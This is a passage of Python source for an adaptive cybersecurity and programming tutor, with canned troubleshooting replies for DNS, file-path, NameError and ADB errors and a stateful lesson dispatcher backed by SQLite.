        if re.search(r'Name or service not known|temporary failure in name resolution', text, re.I):
            state["platform"] = "linux"
            state["error_text"] = "Name or service not known"
            state["attempted_command"] = "ping" if "ping" in low else "network query"
            state["attempted_steps"].append("Check /etc/resolv.conf and default gateway")
            state["step_index"] = 1
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Linux DNS Diagnostic Step 1 of 3: Check Name Resolution\n\n"
                    "**Error Detected**: `Name or service not known`.\n\n"
                    "1. **Check Nameserver**: Verify your system has DNS servers configured: `cat /etc/resolv.conf`.\n"
                    "2. **Test Direct IP**: Check if network routing works without DNS: `ping -c 2 1.1.1.1`.\n"
                    "3. **Local Resolution**: Check if `/etc/hosts` contains the target hostname.\n\n"
                    "*Run `cat /etc/resolv.conf` and tell me what nameserver IP is listed.*"
                )
            }

        # 8. Linux Missing File Error Check
        if re.search(r'No such file or directory', text, re.I):
            state["platform"] = "linux"
            state["error_text"] = "No such file or directory"
            state["attempted_command"] = "cat" if "cat" in low else "file access"
            state["attempted_steps"].append("Verify working directory with pwd and list files with ls")
            state["step_index"] = 1
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    "### 🔍 Linux File Diagnostic Step 1 of 2: Path & Existence Check\n\n"
                    "**Error Detected**: `No such file or directory`.\n\n"
                    "1. **Check Working Directory**: Confirm which folder you are currently in: `pwd`.\n"
                    "2. **List Files**: Check if the file exists in your current folder: `ls -la`.\n"
                    "3. **Path Check**: If the file is in another directory, provide its relative path (e.g. `./folder/notes.txt`) or absolute path (e.g. `/home/user/notes.txt`).\n\n"
                    "*Run `pwd` and `ls` to see if the file is in your current directory.*"
                )
            }

        # 9. Python NameError Check
        if re.search(r'NameError:\s*name\s*[\'"]?([a-zA-Z0-9_]+)[\'"]?\s*is not defined', text, re.I):
            m = re.search(r'NameError:\s*name\s*[\'"]?([a-zA-Z0-9_]+)[\'"]?\s*is not defined', text, re.I)
            var_name = m.group(1) if m else "variable"
            state["platform"] = "python"
            state["error_text"] = f"NameError: name '{var_name}' is not defined"
            state["attempted_command"] = f"print({var_name})"
            state["attempted_steps"].append(f"Assign value to '{var_name}' before referencing it")
            state["step_index"] = 1
            self._persist(session_id)
            return {
                "handled": True,
                "resolved": False,
                "response": (
                    f"### 🔍 Python Diagnostic: NameError on `{var_name}`\n\n"
                    f"**Error Detected**: `NameError: name '{var_name}' is not defined`.\n\n"
                    f"- **Root Cause**: Python encountered the variable name `{var_name}`, but no value has been assigned to it yet in the current scope.\n"
                    f"- **How to Fix**: Assign a value to `{var_name}` before using or printing it:\n"
                    f"  ```python\n"
                    f"  {var_name} = 7  # Define the variable first\n"
                    f"  print({var_name})  # Now it works safely!\n"
                    f"  ```\n\n"
                    f"*Try assigning `{var_name} = ...` on the line above where you access it!*"
                )
            }

        # 10. ADB Troubleshooting Flow
        has_adb_signal = "adb" in low and any(w in low for w in ("devices", "unauthorized", "offline", "not found", "cannot connect"))
        is_active_adb = state["step_index"] >= 1 and "adb" in state["attempted_command"].lower()

        if has_adb_signal or is_active_adb:
            state["attempted_command"] = "adb devices"
            state["platform"] = "android"

            if state["step_index"] == 0:
                state["step_index"] = 1
                state["attempted_steps"].append("Verify USB Debugging & data cable")
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": False,
                    "response": (
                        "### 🔍 ADB Diagnostic Step 1 of 4: USB Debugging & Cable\n\n"
                        "**Goal**: Detect the Android device in `adb devices`.\n\n"
                        "1. **Verify Developer Options**: On your phone, go to `Settings > System > Developer Options` and confirm **USB Debugging** is switched **ON**.\n"
                        "2. **Check the Cable**: Some USB cables are 'power-only' charging cables lacking D+/D- data lines. Use a known data-sync cable.\n"
                        "3. **USB Mode**: When plugged in, select **'File Transfer' (MTP)** from the notification shade, not 'Charge only'.\n\n"
                        "*Please check these items, run `adb devices`, and tell me what output appears.*"
                    )
                }
            elif state["step_index"] == 1:
                state["step_index"] = 2
                state["attempted_steps"].append("Authorize RSA host fingerprint")
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": False,
                    "response": (
                        "### 🔍 ADB Diagnostic Step 2 of 4: RSA Key Authorization\n\n"
                        "**Observation**: The device is connected, but may show as `unauthorized`.\n\n"
                        "1. **Unlock Device Screen**: Unlock your phone's screen completely.\n"
                        "2. **Check for Prompt**: Look for the dialog: *'Allow USB debugging from this computer?'*\n"
                        "3. **Check the Box**: Check *'Always allow from this computer'* and tap **Allow**.\n\n"
                        "*After tapping Allow, run `adb devices` again. Does it say `device` now?*"
                    )
                }
            elif state["step_index"] == 2:
                state["step_index"] = 3
                state["attempted_steps"].append("Windows OEM USB Driver / Linux udev rules")
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": False,
                    "response": (
                        "### 🔍 ADB Diagnostic Step 3 of 4: Windows OEM USB Drivers\n\n"
                        "**Observation**: The device is not completing the handshake. On Windows, missing OEM USB drivers commonly prevent ADB recognition.\n\n"
                        "- **On Windows**: Open Device Manager (`devmgmt.msc`). Look under 'Other devices' for yellow exclamation marks. Install OEM USB Driver (e.g. Google USB Driver, Samsung Smart Switch, or manufacturer OEM USB Driver).\n"
                        "- **On Linux**: Ensure your user belongs to the `plugdev` group and `/etc/udev/rules.d/51-android.rules` is installed.\n\n"
                        "*Check Device Manager and let me know if an Android device with an exclamation mark appears.*"
                    )
                }
            elif state["step_index"] >= 3:
                state["step_index"] = 4
                state["attempted_steps"].append("Restart ADB server daemon")
                self._persist(session_id)
                return {
                    "handled": True,
                    "resolved": False,
                    "response": (
                        "### 🔍 ADB Diagnostic Step 4 of 4: ADB Server Restart & Host Reconnection\n\n"
                        "**Observation**: Connection state remains stale or unresponsive.\n\n"
                        "Run these two commands to cleanly restart the local ADB background daemon:\n"
                        "```bash\n"
                        "adb kill-server\n"
                        "adb start-server\n"
                        "adb devices\n"
                        "```\n\n"
                        "*Tell me if the daemon restart detected your device.*"
                    )
                }

        self._persist(session_id)
        return None

        self._persist(session_id)
        return None


# =====================================================================================
# 3. Stateful Adaptive Teaching Engine
# =====================================================================================

class AdaptiveTeachingEngine:
    """Manages adaptive cybersecurity teaching progression, conversation continuity,
    concept breakdowns, and troubleshooting context.
    """

    def __init__(self, db_path: Optional[Union[str, Path]] = None):
        self.db_path = str(db_path) if db_path else None
        self.troubleshooter = AdaptiveTroubleshooter(db_path=self.db_path)
        if self.db_path:
            self._init_sqlite()

    def _init_sqlite(self):
        try:
            with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
                with conn:
                    conn.execute("""
                        CREATE TABLE IF NOT EXISTS adaptive_learning_state (
                            session_id TEXT PRIMARY KEY,
                            root_topic TEXT,
                            sub_concept TEXT,
                            teaching_level TEXT DEFAULT 'beginner',
                            progression_stage TEXT DEFAULT 'introduce',
                            pending_check_question TEXT,
                            pending_check_answer TEXT,
                            completed_concepts TEXT,
                            difficult_concepts TEXT,
                            turn_count INTEGER DEFAULT 0,
                            confusion_count INTEGER DEFAULT 0,
                            example_index INTEGER DEFAULT 0,
                            updated_at REAL NOT NULL
                        )
                    """)
                    cols = [r[1] for r in conn.execute("PRAGMA table_info(adaptive_learning_state)").fetchall()]
                    if "confusion_count" not in cols:
                        conn.execute("ALTER TABLE adaptive_learning_state ADD COLUMN confusion_count INTEGER DEFAULT 0")
                    if "example_index" not in cols:
                        conn.execute("ALTER TABLE adaptive_learning_state ADD COLUMN example_index INTEGER DEFAULT 0")
        except Exception:
            pass

    def get_or_create_state(self, session_id: str) -> Dict[str, Any]:
        if not self.db_path:
            return {
                "session_id": session_id,
                "root_topic": "",
                "sub_concept": None,
                "teaching_level": TeachingLevel.BEGINNER.value,
                "progression_stage": ProgressionStage.INTRODUCE.value,
                "pending_check_question": None,
                "pending_check_answer": None,
                "completed_concepts": [],
                "difficult_concepts": [],
                "turn_count": 0,
                "confusion_count": 0,
                "example_index": 0,
            }

        with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
            row = conn.execute("""
                SELECT root_topic, sub_concept, teaching_level, progression_stage,
                       pending_check_question, pending_check_answer, completed_concepts,
                       difficult_concepts, turn_count, confusion_count, example_index
                FROM adaptive_learning_state
                WHERE session_id = ?
            """, (session_id,)).fetchone()

            if row:
                return {
                    "session_id": session_id,
                    "root_topic": row[0] or "",
                    "sub_concept": row[1],
                    "teaching_level": row[2] or TeachingLevel.BEGINNER.value,
                    "progression_stage": row[3] or ProgressionStage.INTRODUCE.value,
                    "pending_check_question": row[4],
                    "pending_check_answer": row[5],
                    "completed_concepts": json.loads(row[6]) if row[6] else [],
                    "difficult_concepts": json.loads(row[7]) if row[7] else [],
                    "turn_count": row[8] or 0,
                    "confusion_count": row[9] if len(row) > 9 and row[9] is not None else 0,
                    "example_index": row[10] if len(row) > 10 and row[10] is not None else 0,
                }

            # Create new row
            with conn:
                conn.execute("""
                    INSERT INTO adaptive_learning_state (session_id, root_topic, teaching_level, progression_stage, updated_at)
                    VALUES (?, '', 'beginner', 'introduce', ?)
                    ON CONFLICT(session_id) DO NOTHING
                """, (session_id, time.time()))

            return {
                "session_id": session_id,
                "root_topic": "",
                "sub_concept": None,
                "teaching_level": TeachingLevel.BEGINNER.value,
                "progression_stage": ProgressionStage.INTRODUCE.value,
                "pending_check_question": None,
                "pending_check_answer": None,
                "completed_concepts": [],
                "difficult_concepts": [],
                "turn_count": 0,
                "confusion_count": 0,
                "example_index": 0,
            }

    def save_state(self, state: Dict[str, Any]):
        if not self.db_path:
            return
        with contextlib.closing(sqlite3.connect(self.db_path)) as conn:
            with conn:
                conn.execute("""
                    INSERT INTO adaptive_learning_state (
                        session_id, root_topic, sub_concept, teaching_level,
                        progression_stage, pending_check_question, pending_check_answer,
                        completed_concepts, difficult_concepts, turn_count,
                        confusion_count, example_index, updated_at
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                    ON CONFLICT(session_id) DO UPDATE SET
                        root_topic = excluded.root_topic,
                        sub_concept = excluded.sub_concept,
                        teaching_level = excluded.teaching_level,
                        progression_stage = excluded.progression_stage,
                        pending_check_question = excluded.pending_check_question,
                        pending_check_answer = excluded.pending_check_answer,
                        completed_concepts = excluded.completed_concepts,
                        difficult_concepts = excluded.difficult_concepts,
                        turn_count = excluded.turn_count,
                        confusion_count = excluded.confusion_count,
                        example_index = excluded.example_index,
                        updated_at = excluded.updated_at
                """, (
                    state["session_id"],
                    state["root_topic"],
                    state.get("sub_concept"),
                    state.get("teaching_level", TeachingLevel.BEGINNER.value),
                    state.get("progression_stage", ProgressionStage.INTRODUCE.value),
                    state.get("pending_check_question"),
                    state.get("pending_check_answer"),
                    json.dumps(state.get("completed_concepts", [])),
                    json.dumps(state.get("difficult_concepts", [])),
                    state.get("turn_count", 0),
                    state.get("confusion_count", 0),
                    state.get("example_index", 0),
                    time.time(),
                ))

    def record_confusion(self, session_id: str):
        state = self.get_or_create_state(session_id)
        state["teaching_level"] = TeachingLevel.BEGINNER.value
        state["confusion_count"] = state.get("confusion_count", 0) + 1
        current = state.get("sub_concept") or state.get("root_topic") or "Concept"
        diff = set(state.get("difficult_concepts", []))
        diff.add(current)
        state["difficult_concepts"] = list(diff)
        self.save_state(state)
        state["pending_check_question"] = None
        state["pending_check_answer"] = None
        self.save_state(state)

    # -------------------------------------------------------------------------
    # Intent and Pattern Matchers
    # -------------------------------------------------------------------------

    @staticmethod
    def is_confusion(text: str) -> bool:
        low = text.lower().strip()
        if low in ("x.x", "simplify", "explain simply", "too complex", "simple", "explain again", "explain that again"):
            return True
        return bool(re.search(
            r"\b(?:confused|still confused|don'?t understand|dont understand|do not understand|do not get it|makes no sense|lost me|too complex|too hard|simpler|different example|try a different example|more simple|explain again)\b",
            low
        ))

    @staticmethod
    def is_understanding(text: str) -> bool:
        low = text.lower().strip()
        from .question_intent import new_topic
        if new_topic(text) is not None:
            return True
        patterns = (
            r"\bi understand\b", r"\bi get it\b", r"\bmakes sense\b",
            r"\bgot it\b", r"\bthat is clear\b", r"\bi follow\b",
            r"\bunderstood\b", r"\bclear now\b"
        )
        return any(re.search(p, low) for p in patterns)

    @staticmethod
    def is_example_request(text: str) -> bool:
        low = text.lower().strip()
        patterns = (
            r"\b(?:show|give)(?: me)? (?:[a-z]+\s+)*example\b",
            r"\bcode example\b", r"\banother example\b", r"\bmore examples\b",
            r"^example\b", r"\bexample\b"
        )
        return any(re.search(p, low) for p in patterns)

    @staticmethod
    def is_go_back(text: str) -> bool:
        low = text.lower().strip()
        patterns = (
            r"\bgo back\b", r"\bback to (?:the )?(?:original )?(?:lesson|topic)\b",
            r"\breturn to (?:the )?(?:lesson|topic)\b", r"^back\b", r"^return\b"
        )
        return any(re.search(p, low) for p in patterns)

    @staticmethod
    def is_topic_change(text: str) -> bool:
        low = text.lower().strip()
        patterns = (
            r"\bteach me something else\b", r"\bchange (?:the )?topic\b",
            r"\bdifferent topic\b", r"\blet'?s switch topics?\b",
            r"\bsomething different\b", r"^new topic\b", r"\bnew topic:\b"
        )
        return any(re.search(p, low) for p in patterns)

    @staticmethod
    def detect_sub_concept(text: str, parent_topic: str) -> Optional[str]:
        low = text.lower()
        # Python classes sub-concepts
        if any(k in parent_topic.lower() for k in ("python classes", "class", "oop")):
            if re.search(r"\bself\b", low) or "don't understand self" in low:
                return "self"
            if re.search(r"\b__init__\b|\binit\b|\bconstructors?\b", low):
                return "init"
            if re.search(r"\bmethods?\b", low):
                return "methods"
            if re.search(r"\binheritance\b|\bchild class\b|\bparent class\b", low):
                return "inheritance"

        # Python variables sub-concepts
        if any(k in parent_topic.lower() for k in ("variable", "nameerror")):
            if re.search(r"\bnameerror\b|\bnot defined\b", low):
                return "name_error"

        # Python lists sub-concepts
        if any(k in parent_topic.lower() for k in ("list", "lists")):
            if re.search(r"\bindex\b|\bindexing\b|\bindexerror\b", low):
                return "indexing"

        # Linux permissions sub-concepts
        if any(k in parent_topic.lower() for k in ("permission", "chmod", "least privilege")):
            if re.search(r"\bchmod\b", low):
                return "chmod"
            if re.search(r"\bleast privilege\b", low):
                return "least_privilege"

        # Linux paths sub-concepts
        if any(k in parent_topic.lower() for k in ("path", "relative", "absolute")):
            if re.search(r"\brelative\b|\b\.\.\b|\bparent directory\b", low):
                return "relative_path"

        # DNS sub-concepts
        if any(k in parent_topic.lower() for k in ("dns", "resolver", "domain")):
            if re.search(r"\bresolver\b|\brecursive\b", low):
                return "resolver"

        # Password hashing sub-concepts
        if any(k in parent_topic.lower() for k in ("hash", "hashing", "digest")):
            if re.search(r"\bsalt\b|\bsalting\b", low):
                return "salt"

        # SQL injection sub-concepts
        if "sql" in parent_topic.lower():
            if re.search(r"\bparameterized\b|\bprepared statement\b", low):
                return "parameterized_queries"

        # Vulnerability / CVE sub-concepts (CVE-2024-4577, CVE-2021-44228, etc.)
        if any(k in parent_topic.lower() for k in ("cve", "4577", "44228", "log4shell", "log4j", "php cgi", "vulnerability")):
            if any(k in low for k in ("how would defenders detect", "how to detect", "detection", "detect", "waf rule", "signature")):
                return "detection"
            if any(k in low for k in ("how to fix", "how to mitigate", "mitigation", "patch", "remediation")):
                return "mitigation"
            if any(k in low for k in ("best fit", "best-fit", "bestfit", "widechartomultibyte", "soft hyphen")):
                return "best_fit"

        # Generic pattern matching registered curriculum sub_concepts
        curriculum = resolve_curriculum(parent_topic)
        if curriculum:
            for sc_key in curriculum.sub_concepts:
                if re.search(r"\b" + re.escape(sc_key) + r"\b", low):
                    return sc_key

        return None

    # -------------------------------------------------------------------------
    # Core Adaptive Turn Processor
    # -------------------------------------------------------------------------

    def process_turn(
        self,
        session_id: str,
        message: str,
        current_topic: str = "",
        current_level: str = "beginner",
        conversation_mode: str = "teacher",
        explanation_depth: str = "deep",
        technical_depth: Optional[str] = None,
    ) -> Dict[str, Any]:
        """Main adaptive intelligence turn dispatcher.
        Returns a dictionary with structured response, updated level, and continuation flags.
        """
        state = self.get_or_create_state(session_id)
        state["turn_count"] = state.get("turn_count", 0) + 1
        text = message.strip()
        low = text.lower()

        # A learner's source claim is unverified regardless of quiz state or depth.
        from .answer_screen import unsupported_verification_claim
        if unsupported_verification_claim(text):
            state['pending_check_question']=None;state['pending_check_answer']=None
            self.save_state(state)
            return dict(handled=True,response='### Unverified Source Claim\n\nI cannot independently verify this incident or vulnerability claim using current sources right now. No live source verification has occurred here. Provide an attributable source excerpt for review; a claimed check alone does not confirm the finding. Our lesson context is preserved.',new_level=state['teaching_level'],root_topic=state['root_topic'],sub_concept=state['sub_concept'],stage=ProgressionStage.EXPLAIN.value)

        # Sync active topic if current_topic provided
        if current_topic:
            c = resolve_curriculum(current_topic)
            norm = c.title if c and covers_authored_intro(c,current_topic) else current_topic
            if not state.get("root_topic") or state.get("root_topic") == "Python Classes & OOP" and "class" not in current_topic.lower():
                state["root_topic"] = norm

        # ---------------------------------------------------------------------
        # 1. Troubleshooting Check (Stateful Diagnostic Flow)
        # ---------------------------------------------------------------------
        if self.is_topic_change(text) or re.match(r'^teach me\s+',low):self.troubleshooter.reset(session_id)
        ts_res = self.troubleshooter.process_troubleshooting_turn(
            session_id, text, current_topic=state.get("root_topic") or current_topic
        )
        if ts_res and ts_res.get("handled"):
            if ts_res.get("resolved"):
                state["sub_concept"] = None
                state["progression_stage"] = ProgressionStage.EXPLAIN.value
            self.save_state(state)
            return {
                "handled": True,
                "response": ts_res["response"],
                "new_level": state["teaching_level"],
                "root_topic": state["root_topic"],
                "sub_concept": state["sub_concept"],
                "stage": "troubleshooting",
                "follow_ups": ["Reply 'continue' to resume lesson", "Ask a question about the fix"],
            }

        # ---------------------------------------------------------------------
        # 2. Priority Navigation: Topic Change / New Lesson Request
        # (Must take priority over pending comprehension check evaluation!)
        # ---------------------------------------------------------------------
        # Check explicit "New topic: teach me X" or "Teach me X" or "Explain X"
        new_top_match = re.search(r"^new topic:\s*(.+?)[.!?]*$", low)
        lesson_match = re.search(r"^\s*(?:teach me|learn about|study|start lesson on|explain|tell me about)\s+(.+?)(?:[\s.!?]*)$", low)
        
        from .question_intent import new_topic
        requested_topic = new_topic(text)
        target_lesson = None
        initial_question=re.match(r"^(?:what (?:is|are|does)|how does)\s+(.+?)[?!.]*$",low) if not state.get('root_topic') or state.get('root_topic')=='Cybersecurity Foundations' else None
        if initial_question:target_lesson=initial_question[1]
        if new_top_match:
            raw_target = new_top_match.group(1).strip()
            # If the user wrote "New topic: teach me DNS.", extract "DNS"
            m_inner = re.search(r"^(?:teach me|learn about|study)\s+(.+)$", raw_target)
            target_lesson = m_inner.group(1).strip() if m_inner else raw_target
        elif lesson_match and (not state.get("root_topic") or re.match(r"^(?:teach me|learn about|study|start lesson on)\s+",low)) and not re.search(r"\b(?:again|more|that|it|why|how|whether)\b|the difference|something else|anything else|something different",low):
            target_lesson = lesson_match.group(1).strip()
            if target_lesson.lower() in ("something else", "anything else", "something different"):
                target_lesson = None

        if requested_topic is not None:
            target_lesson = requested_topic

        if target_lesson:
            curriculum = resolve_curriculum(target_lesson)
            if curriculum and covers_authored_intro(curriculum,target_lesson):
                title = curriculum.title
                state["root_topic"] = title
                state["sub_concept"] = None
                state["progression_stage"] = ProgressionStage.EXPLAIN.value
                state["teaching_level"] = current_level if current_level in ("beginner","intermediate","advanced") else "beginner"
                state["pending_check_question"] = curriculum.comprehension_question if explanation_depth!="quick" else None
                state["pending_check_answer"] = curriculum.expected_answer if explanation_depth!="quick" else None
                state["confusion_count"] = 0
                state["example_index"] = 0
                self.save_state(state)

                from .teaching_render import render_intro
                explanation=render_intro(curriculum,state['teaching_level'],explanation_depth,technical_depth)
                return {
                    "handled": True,
                    "response": explanation,
                    "new_level": state["teaching_level"],
                    "root_topic": title,
                    "sub_concept": None,
                    "stage": ProgressionStage.EXPLAIN.value,
                    "follow_ups": ["Reply with your answer", "Reply 'show example'", "Reply 'x.x'"],
                }

        if target_lesson and (requested_topic is not None or re.match(r"^(?:teach me|learn about|study|start lesson on)\s+", low)):
            # A named uncovered topic belongs to the model fallback, not the topic picker or old quiz.
            state.update(root_topic=target_lesson, sub_concept=None, pending_check_question=None,
                         pending_check_answer=None, confusion_count=0, example_index=0,
                         progression_stage=ProgressionStage.EXPLAIN.value)
            self.save_state(state)
            return dict(handled=False, root_topic=target_lesson, sub_concept=None)

        # Bare topic change request without naming topic ("change topic", "teach me something else")
        if self.is_topic_change(text):
            state["root_topic"] = ""
            state["sub_concept"] = None
            state["progression_stage"] = ProgressionStage.INTRODUCE.value
            state["pending_check_question"] = None
            state["pending_check_answer"] = None
            self.save_state(state)
            return {
                "handled": True,
                "response": (
                    "### 🔄 Topic Change Requested\n\n"
                    "I have cleared our previous lesson context! What would you like to explore next?\n\n"
                    "Here are popular cybersecurity and programming subjects we can study:\n"
                    "1. **Python Classes & OOP** (blueprints, objects, `self`, inheritance)\n"
                    "2. **Linux File Permissions** (`chmod`, octal notation, least privilege)\n"
                    "3. **SQL Injection Defense** (parameterized queries, prepared statements)\n"
                    "4. **Linux Absolute & Relative Paths** (`pwd`, root `/`, parent directory `..`)\n"
                    "5. **DNS & Network Resolution** (domain names, resolver, unencrypted port 53)\n"
                    "6. **Password Hashing & Digests** (one-way digests, salt, rainbow tables)\n\n"
                    "*Tell me which topic you want to start, or name any other cybersecurity concept!*"
                ),
                "new_level": state["teaching_level"],
                "root_topic": "",
                "sub_concept": None,
                "stage": ProgressionStage.INTRODUCE.value,
                "follow_ups": ["Teach me Python classes", "Teach me Linux permissions", "Teach me DNS", "Teach me password hashing"],
            }

        # ---------------------------------------------------------------------
        # 3. Sub-concept Drill: "I don't understand self", "What about chmod", etc.
        # (Must be checked BEFORE general confusion so sub-concept queries aren't intercepted as generic x.x!)
        # ---------------------------------------------------------------------
        active_root = state.get("root_topic") or current_topic or ""
        sub_detected = self.detect_sub_concept(text, active_root)
        if sub_detected:
            state["sub_concept"] = sub_detected
            state["progression_stage"] = ProgressionStage.EXPLAIN.value
            state["teaching_level"] = TeachingLevel.BEGINNER.value

            curriculum = resolve_curriculum(active_root)
            sub_data = curriculum.sub_concepts.get(sub_detected) if curriculum else None

            if sub_data:
                state["pending_check_question"] = sub_data.comprehension_question
                state["pending_check_answer"] = sub_data.expected_answer
                self.save_state(state)

                resp = (
                    f"### 💡 Focused Breakdown: `{sub_data.name}` in {active_root}\n\n"
                    f"*(Keeping our broader lesson on **{active_root}** active while we clarify `{sub_data.name}`!)*\n\n"
                    f"#### Everyday Analogy\n{sub_data.analogy}\n\n"
                    f"#### How It Works\n{sub_data.explanation}\n\n"
                    f"#### In Action\n{sub_data.example_code}\n\n"
                    f"#### {sub_data.comprehension_question}\n\n"
                    f"*Reply with your answer to check your understanding, or reply 'show example' for another example!*"
                )
            else:
                clean_sub = sub_detected.replace("_", " ")
                resp = (
                    f"### 💡 Focused Breakdown: `{clean_sub}` in {active_root}\n\n"
                    f"*(Preserving your lesson on **{active_root}**)*\n\n"
                    f"**Core Idea**: `{clean_sub}` represents a key building block within {active_root}. "
                    f"It ensures operations act on the exact data you intend without ambiguity.\n\n"
                    f"- Reply **'show example'** to see `{clean_sub}` in action.\n"
                    f"- Reply **'go back'** to return to {active_root}."
                )
                self.save_state(state)

            return {
                "handled": True,
                "response": resp,
                "new_level": TeachingLevel.BEGINNER.value,
                "root_topic": active_root,
                "sub_concept": sub_detected,
                "stage": ProgressionStage.EXPLAIN.value,
                "follow_ups": ["Reply with your answer", "Reply 'show example'", "Reply 'go back'"],
            }

        # ---------------------------------------------------------------------
        # 4. Priority Confusion / Simplification ("x.x", "still confused", "explain again")
        # ---------------------------------------------------------------------
        if self.is_confusion(text):
            if not covers_authored_intro(resolve_curriculum(state.get("root_topic") or current_topic),state.get("root_topic") or current_topic):
                return {"handled": False}
            state["teaching_level"] = TeachingLevel.BEGINNER.value  # Always drop to beginner on confusion!
            state["pending_check_question"] = None
            state["pending_check_answer"] = None
            state["confusion_count"] = state.get("confusion_count", 0) + 1
            conf_depth = state["confusion_count"]

            active_sub = state.get("sub_concept")
            active_root = state.get("root_topic") or current_topic or "Cybersecurity Foundations"
            curriculum = resolve_curriculum(active_root)

            if active_sub and curriculum and active_sub in curriculum.sub_concepts:
                sub_data = curriculum.sub_concepts[active_sub]
                if conf_depth == 1:
                    hint=sub_data.hints[0] if sub_data.hints else sub_data.explanation
                    resp=f"### Ultra-Simple Reteach (x.x): {sub_data.title}\n\nLet's focus on one point: {hint}\n\n{sub_data.explanation}\n\nTell me which word or step is unclear. Our parent lesson is {active_root}."
                elif conf_depth == 2 and sub_data.name == "self":
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): `{sub_data.name}` (Translation View)\n\n"
                        f"Let's look at how Python executes methods under the hood:\n\n"
                        f"When you write `rover.speak()`, Python secretly translates it to:\n"
                        f"`Dog.speak(rover)`.\n\n"
                        f"The parameter `self` is simply the parameter inside the function that catches `rover`! "
                        f"Calling it `self` is standard convention, but it is an ordinary parameter name, not a reserved language keyword.\n\n"
                        f"```python\n"
                        f"class Dog:\n"
                        f"    def speak(self):  # 'self' receives the dog instance\n"
                        f"        return f\"{{self.name}} says woof!\"\n"
                        f"```\n\n"
                        f"- Reply **'show example'** to see it with a tiny demonstration.\n"
                        f"- Reply **'go back'** to return to {active_root}."
                    )
                elif conf_depth >= 3 and sub_data.name == "self":
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): `{sub_data.name}` (Nametag Metaphor)\n\n"
                        f"Think of `self` as a personal nametag worn by an object:\n\n"
                        f"If you have 100 people in a room, each person wears their own nametag (`self.name`). "
                        f"When person A speaks, they read their own nametag; when person B speaks, they read theirs.\n\n"
                        f"In code, writing `self.flavor = 'oatmeal'` writes 'oatmeal' on THIS cookie's nametag, leaving all other cookies untouched.\n\n"
                        f"- Reply **'show example'** to see this in a 3-line script.\n"
                        f"- Reply **'go back'** to return to {active_root}."
                    )
                elif conf_depth >= 3:
                    hint=sub_data.hints[-1] if sub_data.hints else sub_data.analogy
                    resp=f"### One small step: {sub_data.title}\n\n{hint}\n\nParent lesson: {active_root}. Tell me the exact word or line that is unclear before we add another idea."
                else:
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): `{sub_data.name}`\n\n"
                        f"Let's reset and explain `{sub_data.name}` using the simplest possible analogy:\n\n"
                        f"{sub_data.analogy}\n\n"
                        f"**Core Principle**: {sub_data.explanation}\n\n"
                        f"- Reply **'show example'** to see it with a tiny demonstration.\n"
                        f"- Reply **'go back'** to return to {active_root}."
                    )
            elif curriculum:
                from .teaching_simplifications import SIMPLE_LESSONS
                simple=SIMPLE_LESSONS.get(curriculum.topic_id)
                if conf_depth == 1 and simple:
                    meaning,example=simple
                    resp=f"### Ultra-Simple Reteach (x.x): {curriculum.title}\n\n{meaning}\n\n{example}\n\nTell me which step is unclear, or ask for another example."
                elif conf_depth == 2 and curriculum.secondary_analogy and curriculum.secondary_example:
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): {curriculum.title}\n\n"
                        f"Let's try a completely different everyday analogy:\n\n"
                        f"{curriculum.secondary_analogy}\n\n"
                        f"#### Working Code Demonstration:\n"
                        f"{curriculum.secondary_example}\n\n"
                        f"- Reply **'show example'** for another perspective.\n"
                        f"- Or tell me which part feels confusing!"
                    )
                elif conf_depth >= 3 and curriculum.tertiary_analogy and curriculum.tertiary_example:
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): {curriculum.title}\n\n"
                        f"Let's strip this down to the absolute bare essentials:\n\n"
                        f"{curriculum.tertiary_analogy}\n\n"
                        f"{curriculum.tertiary_example}\n\n"
                        f"- Reply **'show example'** to proceed.\n"
                        f"- Or tell me what specific question you have!"
                    )
                else:
                    resp = (
                        f"### 💡 Ultra-Simple Reteach (x.x): {curriculum.title}\n\n"
                        f"Let's restart from the beginning with a fresh everyday analogy:\n\n"
                        f"{curriculum.analogy}\n\n"
                        f"**Core Principle**:\n"
                        f"{curriculum.beginner_explanation}\n\n"
                        f"- Reply **'show example'** for a tiny beginner example.\n"
                        f"- Or tell me which part feels confusing!"
                    )
            else:
                resp = (
                    f"### 💡 Simplified Reteach (x.x): {active_root}\n\n"
                    f"Let's strip away all technical jargon:\n\n"
                    f"Think of {active_root} in terms of everyday safety boundaries: "
                    f"the core rule is always establishing clear trust and verifying permissions before processing actions.\n\n"
                    f"- Reply **'show example'** for a minimal demonstration.\n"
                    f"- Or tell me what specific question you have!"
                )

            self.save_state(state)
            return {
                "handled": True,
                "response": resp,
                "new_level": TeachingLevel.BEGINNER.value,
                "root_topic": active_root,
                "sub_concept": active_sub,
                "stage": ProgressionStage.EXPLAIN.value,
                "follow_ups": ["Reply 'show example'", "Reply 'go back'", "I understand now"],
            }

        # ---------------------------------------------------------------------
        # 4. Navigation: "Go back" / Return to parent lesson
        # ---------------------------------------------------------------------
        if self.is_go_back(text):
            root = state.get("root_topic") or current_topic or "Core Lesson"
            prev_sub = state.get("sub_concept")
            state["sub_concept"] = None
            state["progression_stage"] = ProgressionStage.EXPLAIN.value
            state["pending_check_question"] = None
            state["pending_check_answer"] = None
            self.save_state(state)
            sub_note = f" (after exploring `{prev_sub}`)" if prev_sub else ""
            return {
                "handled": True,
                "response": (
                    f"### 📖 Returning to Core Lesson: {root}{sub_note}\n\n"
                    f"Welcome back to our main lesson on **{root}**!\n\n"
                    f"Here is where we stand:\n"
                    f"- We have established the fundamental principles.\n"
                    f"- We are ready to continue or test your skills.\n\n"
                    f"- Reply **'continue'** to advance to the next section.\n"
                    f"- Reply **'show example'** to view a concrete code or command demonstration.\n"
                    f"- Reply **'practice'** for an interactive practice exercise."
                ),
                "new_level": state["teaching_level"],
                "root_topic": root,
                "sub_concept": None,
                "stage": ProgressionStage.EXPLAIN.value,
